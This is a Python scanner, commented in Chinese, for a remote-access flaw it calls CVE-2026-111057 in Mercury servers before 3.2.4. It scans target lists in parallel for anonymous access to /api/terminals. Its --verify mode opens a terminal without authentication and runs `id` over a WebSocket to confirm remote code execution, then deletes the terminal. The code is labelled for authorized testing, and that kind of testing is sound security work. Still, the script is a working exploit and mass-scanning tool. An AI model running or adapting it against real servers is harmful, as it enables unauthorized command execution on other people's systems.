#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
CVE-2026-111057 漏洞扫描脚本 —— Mercury < 3.2.4 未认证终端访问

两档检测:
  [safe]  被动/轻量模式 (默认):
      - GET / 指纹识别是否为 Mercury / Jupyter Server
      - GET /api/terminals 匿名探测:
          HTTP 200            -> 存在漏洞 (blocklist 绕过)
          HTTP 401/403/redirect -> 已修复或不可匿名访问
      不创建任何资源, 对目标无副作用。

  [verify] 主动验证模式 (--verify):
      - 在 safe 判阳后, POST /api/terminals 创建终端
      - WebSocket 执行一次 `id` 验证命令执行能力
      - DELETE 终端清理现场
      会短暂创建一个终端进程, 仅用于授权目标。

用法:
  python cve_2026_111057_scan.py -u http://127.0.0.1:8323
  python cve_2026_111057_scan.py -f targets.txt -t 20 -o result.json --csv result.csv
  python cve_2026_111057_scan.py -f targets.txt --verify --proxy http://127.0.0.1:8080

依赖: pip install requests ; --verify 额外需要 websocket-client
"""
import argparse
import concurrent.futures as cf
import csv
import json
import sys
import time

import requests

requests.packages.urllib3.disable_warnings()

UA = "CVE-2026-111057-scanner/1.0 (authorized-scan)"
CVE = "CVE-2026-111057"


def normalize(url):
    url = url.strip()
    if not url:
        return None
    if not url.startswith(("http://", "https://")):
        url = "http://" + url
    return url.rstrip("/")


def fingerprint(base, session, timeout):
    """识别目标是否为 Mercury/Jupyter Server, 并尝试拿版本线索"""
    info = {"mercury_hint": False, "server": "", "title_hint": ""}
    try:
        r = session.get(base + "/", timeout=timeout, verify=False,
                        allow_redirects=True)
        info["server"] = r.headers.get("Server", "")
        body = r.text.lower()
        if "mercury" in body or "runmercury" in body:
            info["mercury_hint"] = True
            info["title_hint"] = "body-contains-mercury"
        # Jupyter Server 的 API 根路径一般匿名可见
        api = session.get(base + "/api", timeout=timeout, verify=False)
        if api.status_code == 200 and "version" in api.text.lower():
            info["title_hint"] = (info["title_hint"] + ";jupyter-api").strip(";")
    except requests.RequestException:
        pass
    return info


def safe_check(base, session, timeout):
    """
    轻量判定: 匿名 GET /api/terminals
      200         -> vulnerable
      401/403/3xx -> not-vulnerable / unknown
    """
    r = session.get(base + "/api/terminals",
                    timeout=timeout, verify=False, allow_redirects=False)
    if r.status_code == 200:
        return "vulnerable", f"GET /api/terminals -> 200 (匿名可访问终端列表)"
    if r.status_code in (401, 403):
        return "not-vulnerable", f"GET /api/terminals -> {r.status_code} (被拦截)"
    if 300 <= r.status_code < 400:
        return "unknown", f"GET /api/terminals -> {r.status_code} redirect to {r.headers.get('Location','')}"
    return "unknown", f"GET /api/terminals -> {r.status_code}"


def active_verify(base, session, timeout):
    """主动验证: 创建终端 + WS 执行 id + 清理。成功返回 (True, evidence)"""
    try:
        import websocket  # 延迟导入, safe 模式不依赖
    except ImportError:
        return False, "缺少依赖 websocket-client, pip install websocket-client"

    r = session.post(base + "/api/terminals", json={},
                     timeout=timeout, verify=False)
    if r.status_code not in (200, 201):  # jupyter_server 新版返回 200, 旧版 201
        return False, f"POST /api/terminals -> {r.status_code}"
    name = r.json().get("name")
    evidence = f"terminal={name} created"
    try:
        ws_url = base.replace("http://", "ws://").replace("https://", "wss://") \
                 + f"/terminals/websocket/{name}"
        ws = websocket.create_connection(ws_url, timeout=timeout,
                                         header=[f"User-Agent: {UA}"],
                                         origin=base)
        ws.send(json.dumps(["stdin", "id\n"]))
        out, deadline = [], time.time() + timeout
        while time.time() < deadline:
            try:
                ws.settimeout(max(0.1, deadline - time.time()))
                msg = json.loads(ws.recv())
            except Exception:
                break
            if msg[0] == "stdout":
                out.append(msg[1])
                if "uid=" in "".join(out):
                    break
        ws.close()
        text = "".join(out)
        if "uid=" in text:
            line = next((l for l in text.splitlines() if "uid=" in l), text.strip())
            return True, f"{evidence}; RCE confirmed: {line}"
        return True, f"{evidence}; WS 通道建立但未匹配 uid=, 需人工确认"
    except Exception as e:
        return False, f"{evidence}; WS 阶段异常: {e}"
    finally:
        try:
            session.delete(base + f"/api/terminals/{name}",
                           timeout=timeout, verify=False)
        except Exception:
            pass


def scan_one(raw_url, timeout, verify, proxy):
    base = normalize(raw_url)
    result = {
        "target": raw_url.strip(), "url": base, "cve": CVE,
        "status": "error", "detail": "", "fingerprint": {},
        "verified": False, "time": time.strftime("%Y-%m-%d %H:%M:%S"),
    }
    if not base:
        result["detail"] = "空行/非法 URL"
        return result

    session = requests.Session()
    session.headers.update({"User-Agent": UA})
    if proxy:
        session.proxies = {"http": proxy, "https": proxy}
    try:
        result["fingerprint"] = fingerprint(base, session, timeout)
        status, detail = safe_check(base, session, timeout)
        result["status"], result["detail"] = status, detail
        if status == "vulnerable" and verify:
            ok, ev = active_verify(base, session, timeout)
            result["verified"] = ok
            result["detail"] += " | verify: " + ev
            if not ok:
                result["status"] = "suspected"
    except requests.RequestException as e:
        result["detail"] = f"连接失败: {type(e).__name__}: {e}"
    return result


def main():
    ap = argparse.ArgumentParser(
        description=f"{CVE} Mercury 未认证终端 RCE 批量扫描 (默认轻量无副作用)")
    g = ap.add_mutually_exclusive_group(required=True)
    g.add_argument("-u", "--url", help="单个目标 URL")
    g.add_argument("-f", "--file", help="目标列表文件, 每行一个")
    ap.add_argument("-t", "--threads", type=int, default=10, help="并发线程 (默认 10)")
    ap.add_argument("--timeout", type=int, default=10, help="单请求超时秒数 (默认 10)")
    ap.add_argument("--verify", action="store_true",
                    help="主动验证模式: 创建终端执行 id 后清理 (仅限授权目标)")
    ap.add_argument("--proxy", help="HTTP 代理, 如 http://127.0.0.1:8080")
    ap.add_argument("-o", "--output", help="JSON 结果输出路径")
    ap.add_argument("--csv", help="CSV 结果输出路径")
    args = ap.parse_args()

    targets = [args.url] if args.url else [
        l for l in open(args.file, encoding="utf-8").read().splitlines() if l.strip()
    ]
    print(f"[*] {CVE} 扫描开始 | 目标 {len(targets)} 个 | 线程 {args.threads} | "
          f"模式 {'verify(主动)' if args.verify else 'safe(轻量)'}")

    results = []
    with cf.ThreadPoolExecutor(max_workers=args.threads) as pool:
        futs = {pool.submit(scan_one, u, args.timeout, args.verify, args.proxy): u
                for u in targets}
        for fut in cf.as_completed(futs):
            r = fut.result()
            results.append(r)
            mark = {"vulnerable": "[+]", "suspected": "[?]",
                    "not-vulnerable": "[-]", "unknown": "[?]"}.get(r["status"], "[!]")
            print(f"{mark} {r['url']:<40} {r['status']:<14} {r['detail'][:100]}")

    # 汇总
    stats = {}
    for r in results:
        stats[r["status"]] = stats.get(r["status"], 0) + 1
    print("\n[*] 汇总: " + ", ".join(f"{k}={v}" for k, v in sorted(stats.items())))

    if args.output:
        with open(args.output, "w", encoding="utf-8") as fp:
            json.dump(results, fp, ensure_ascii=False, indent=2)
        print(f"[*] JSON 已写入 {args.output}")
    if args.csv:
        with open(args.csv, "w", newline="", encoding="utf-8-sig") as fp:
            w = csv.DictWriter(fp, fieldnames=["target", "url", "cve", "status",
                                               "verified", "detail", "time"])
            w.writeheader()
            for r in results:
                w.writerow({k: r[k] for k in w.fieldnames})
        print(f"[*] CSV 已写入 {args.csv}")


if __name__ == "__main__":
    main()
